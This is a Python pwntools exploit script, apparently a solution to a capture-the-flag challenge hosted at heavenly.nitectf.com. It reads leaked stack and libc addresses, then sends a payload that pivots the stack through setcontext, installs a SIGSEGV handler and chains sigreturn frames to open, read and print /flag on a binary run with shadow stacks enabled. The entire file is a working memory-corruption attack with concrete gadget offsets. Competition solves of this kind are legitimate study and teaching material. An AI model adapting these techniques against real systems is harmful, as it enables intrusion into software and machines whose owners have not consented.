#!/usr/bin/env python3
import argparse
import struct

from pwn import ELF, SigreturnFrame, context, process, remote


def put64(blob, offset, value):
    struct.pack_into("<Q", blob, offset, value & 0xffffffffffffffff)


def exploit(io, libc):
    pointers = []
    while len(pointers) < 2:
        line = io.recvline(timeout=10)
        if not line:
            raise RuntimeError("service closed before sending its address leaks")
        for token in line.split():
            if token.startswith(b"0x"):
                pointers.append(int(token, 16))

    stack_buffer, read_address = pointers
    libc.address = read_address - libc.sym["read"]

    setcontext_ec = libc.sym["setcontext"] + 0xEC
    pivot_r8 = libc.address + 0x45109       # mov rsp,r8; mov rbp,r9; jmp rdx
    pop_rsp_jmp_rcx = libc.address + 0x16C367  # pop rsp; pop rbp; jmp rcx
    leave_ret = libc.address + 0x299D2
    restore_rt = libc.address + 0x45330
    syscall = libc.sym["getppid"] + 9

    action = stack_buffer + 0x200
    temporary_stack = stack_buffer + 0x380
    first_frame = stack_buffer + 0x400
    frame_addresses = [stack_buffer + offset for offset in (0x800, 0xC00, 0x1000, 0x1400)]
    path = stack_buffer + 0x1800
    flag_buffer = stack_buffer + 0x1C00
    safe_stacks = [stack_buffer + offset for offset in (0x3000, 0x3800, 0x4000, 0x4800)]

    payload = bytearray(0x10018)

    # Register SIGSEGV with leave;ret. The invalid oldact faults after installation.
    put64(payload, 0x200, leave_ret)
    struct.pack_into("<I", payload, 0x288, 0x40000000)  # SA_NODEFER
    put64(payload, 0x380, first_frame + 8)

    # setcontext+0xec loads the argument registers and jumps without a ret.
    put64(payload, 0x68, 11)                      # SIGSEGV
    put64(payload, 0x70, action)
    put64(payload, 0x88, pop_rsp_jmp_rcx)
    put64(payload, 0x98, libc.sym["sigaction"])
    put64(payload, 0x28, temporary_stack)
    put64(payload, 0x30, 0)
    put64(payload, 0xA8, pivot_r8)

    contexts = [
        dict(rax=257, rdi=-100, rsi=path, rdx=0, r10=0, rip=syscall),
        dict(rax=0, rdi=3, rsi=flag_buffer, rdx=0x100, r10=0, rip=libc.sym["read"]),
        dict(rax=1, rdi=1, rsi=flag_buffer, rdx=0x100, r10=0, rip=syscall),
        dict(rax=60, rdi=0, rsi=0, rdx=0, r10=0, rip=libc.sym["_exit"]),
    ]

    previous = first_frame
    for index, (frame_address, values, safe_stack) in enumerate(
        zip(frame_addresses, contexts, safe_stacks)
    ):
        put64(payload, previous - stack_buffer + 8, restore_rt)
        frame = SigreturnFrame()
        for register, value in values.items():
            setattr(frame, register, value)
        frame.rbp = frame_address
        frame.rsp = safe_stack
        start = previous - stack_buffer + 16
        payload[start:start + len(bytes(frame))] = bytes(frame)
        previous = frame_address

    payload[path - stack_buffer:path - stack_buffer + 6] = b"/flag\0"
    put64(payload, 0x10000, setcontext_ec)
    io.send(bytes(payload))
    return io.recvall(timeout=15)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--remote", action="store_true")
    parser.add_argument("--host", default="heavenly.nitectf.com")
    parser.add_argument("--port", type=int, default=1337)
    parser.add_argument("--directory", default="/tmp/heavenly-tribulation/handout-7")
    parser.add_argument("--debug", action="store_true")
    args = parser.parse_args()

    context.clear(arch="amd64")
    context.log_level = "debug" if args.debug else "error"
    libc = ELF(f"{args.directory}/libc.so.6", checksec=False)
    if args.remote:
        io = remote(args.host, args.port)
    else:
        io = process(
            [f"{args.directory}/ld-linux-x86-64.so.2", "--library-path", args.directory,
             f"{args.directory}/azureheavenSect"],
            env={"GLIBC_TUNABLES": "glibc.cpu.hwcaps=SHSTK"},
        )
    output = exploit(io, libc)
    print(output.rstrip(b"\0").decode("latin-1"), end="")


if __name__ == "__main__":
    main()
